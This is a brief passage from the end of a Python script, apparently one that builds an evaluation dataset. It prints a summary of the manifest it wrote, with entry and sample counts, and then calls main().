    print(f"Wrote {manifest_path} ({len(DATASET_ROWS)} total entries; {len(primary_rows)} primary evaluation samples; 0 canonical domain overlaps)")


if __name__ == "__main__":
    main()
